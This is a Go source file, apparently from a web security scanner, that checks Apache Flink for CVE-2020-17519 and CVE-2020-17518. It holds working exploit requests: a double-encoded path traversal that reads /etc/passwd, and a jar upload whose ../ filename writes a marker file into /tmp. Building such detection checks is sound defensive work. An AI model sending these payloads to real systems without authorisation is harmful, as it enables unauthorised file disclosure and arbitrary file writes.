package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Flink{}) }

const (
	ruleFlinkRead   = "app.flink.cve-2020-17519"
	ruleFlinkUpload = "app.flink.cve-2020-17518"
)

// flinkMovedOut is the upload handler's answer when the file it was sent
// isn't in its upload directory: written where its name's ../ led.
const flinkMovedOut = "Exactly 1 file must be sent, received 0"

// flinkRead climbs out of the job manager's log directory: the log
// handler decodes the name once more after routing, so %252f is a slash.
var flinkRead = "/jobmanager/logs/" + strings.Repeat("..%252f", 11) + "etc%252fpasswd"

// Flink checks Apache Flink's REST API for CVE-2020-17519 (1.11.0 to
// 1.11.2): the job manager's log handler reads any file the process can,
// without credentials (the REST API has none). Exploited widely.
//
// It reads /config, which names Flink and its version; where the version
// doesn't rule it out, it requests /etc/passwd through the log handler,
// the path sent as written. A passwd line is the finding. Reads only.
// Validated on 1.11.2 and 1.11.3 in test/labs/flink.
//
// At --level intrusive, CVE-2020-17518 (1.5.1 to 1.11.2): the jar upload
// handler writes a file where its name's ../ lead. It uploads a random
// marker named ../../../../tmp/yw<random>.txt; the handler answering that
// it received no file (the file left its upload directory) is firm, and
// the marker read back through the log handler (CVE-2020-17519, where it
// applies) is certain. The marker stays in /tmp.
type Flink struct{}

func (Flink) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.flink",
		Name: "Apache Flink file read (CVE-2020-17519)",
		Description: "On Flink (its REST API's /config), requests /etc/passwd through the job manager's log handler " +
			"(..%252f): the file in the response means any file can be read. Reads only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "Uploads a random marker named " +
			"../../tmp/yw<random>.txt to the jar upload handler (CVE-2020-17518) and reads it back where the log " +
			"handler can; the marker stays in /tmp."}},
		Tags:  []string{"apps", "flink", "java", "traversal", "disclosure"},
		Rules: []string{ruleFlinkRead, ruleFlinkUpload},
	}
}

// flinkAffected is whether v is 1.11.0 to 1.11.2 (unknown versions are
// tried).
func flinkAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	lo, _ := versions.ParseVersion("1.11.0")
	hi, _ := versions.ParseVersion("1.11.2")
	return versions.Compare(pv, lo) >= 0 && versions.Compare(pv, hi) <= 0
}

func (Flink) Run(ctx context.Context, env *engine.Env) error {
	cfg, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/config"}).String())
	if err != nil || cfg.Response.StatusCode != http.StatusOK {
		return nil
	}
	var c struct {
		Version string `json:"flink-version"`
	}
	if json.Unmarshal(cfg.Body, &c) != nil || c.Version == "" {
		return nil // not Flink
	}
	if env.Allows(engine.Intrusive) && flinkUploadAffected(c.Version) {
		if f := flinkUpload(ctx, env, c.Version); f != nil {
			env.Emit(*f)
		}
	}
	if !flinkAffected(c.Version) {
		env.Note("Flink " + c.Version + " is outside CVE-2020-17519's range (1.11.0 to 1.11.2); not tried")
		return nil
	}
	req, err := rawRequest(ctx, env, http.MethodGet, flinkRead, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = flinkRead
	ev.Highlight = string(m)
	ev.Data = map[string]string{"version": c.Version, "shown": "/etc/passwd was served by the job manager's log handler"}
	env.Emit(finding.Finding{RuleID: ruleFlinkRead, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/jobmanager/logs/"}).String(), Method: http.MethodGet,
			Parameter: "log", ParameterIn: "path"},
		Evidence: ev})
	return nil
}

// flinkUploadAffected is whether v is 1.5.1 to 1.11.2 (unknown versions
// are tried).
func flinkUploadAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	lo, _ := versions.ParseVersion("1.5.1")
	hi, _ := versions.ParseVersion("1.11.2")
	return versions.Compare(pv, lo) >= 0 && versions.Compare(pv, hi) <= 0
}

// flinkUpload uploads a marker named ../../tmp/<name> and reads it back
// (CVE-2020-17518).
func flinkUpload(ctx context.Context, env *engine.Env, version string) *finding.Finding {
	name := "yw" + strings.ToLower(inject.Letters(10)) + ".txt"
	marker := "yawast-" + strings.ToLower(inject.Letters(16))
	filename := strings.Repeat("../", 10) + "tmp/" + name
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", `form-data; name="jarfile"; filename="`+filename+`"`)
	h.Set("Content-Type", "application/octet-stream")
	part, err := mw.CreatePart(h)
	if err != nil {
		return nil
	}
	_, _ = part.Write([]byte(marker))
	_ = mw.Close()
	upload := env.Target.ResolveReference(&url.URL{Path: "/jars/upload"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, upload, &body)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", mw.FormDataContentType())
	up, err := env.HTTP.Do(req)
	if err != nil || !strings.Contains(string(up.Body), flinkMovedOut) {
		return nil
	}
	ev := up.Evidence()
	ev.Payload = `filename="` + filename + `"`
	ev.Highlight = flinkMovedOut
	conf := finding.ConfidenceFirm
	shown := "the jar upload handler answered that it received no file: the file named " + filename +
		" left its upload directory (the marker is in /tmp, where the name led)"
	readPath := "/jobmanager/logs/" + strings.Repeat("..%252f", 11) + "tmp%252f" + name
	if rr, err := rawRequest(ctx, env, http.MethodGet, readPath, ""); err == nil {
		if back, err := env.HTTP.Do(rr); err == nil && strings.Contains(string(back.Body), marker) {
			conf = finding.ConfidenceCertain
			shown = "a file uploaded as " + filename + " was written to /tmp/" + name + ": its marker read back through " +
				"the log handler"
			ev.Related = append(ev.Related, back.Exchange("The marker, read back from /tmp"))
		}
	}
	ev.Data = map[string]string{"version": version, "file": "/tmp/" + name + " (left in place)", "shown": shown}
	return &finding.Finding{RuleID: ruleFlinkUpload, Confidence: conf,
		Location: finding.Location{URL: upload, Method: http.MethodPost, Parameter: "jarfile", ParameterIn: "body-multipart"},
		Evidence: ev}
}
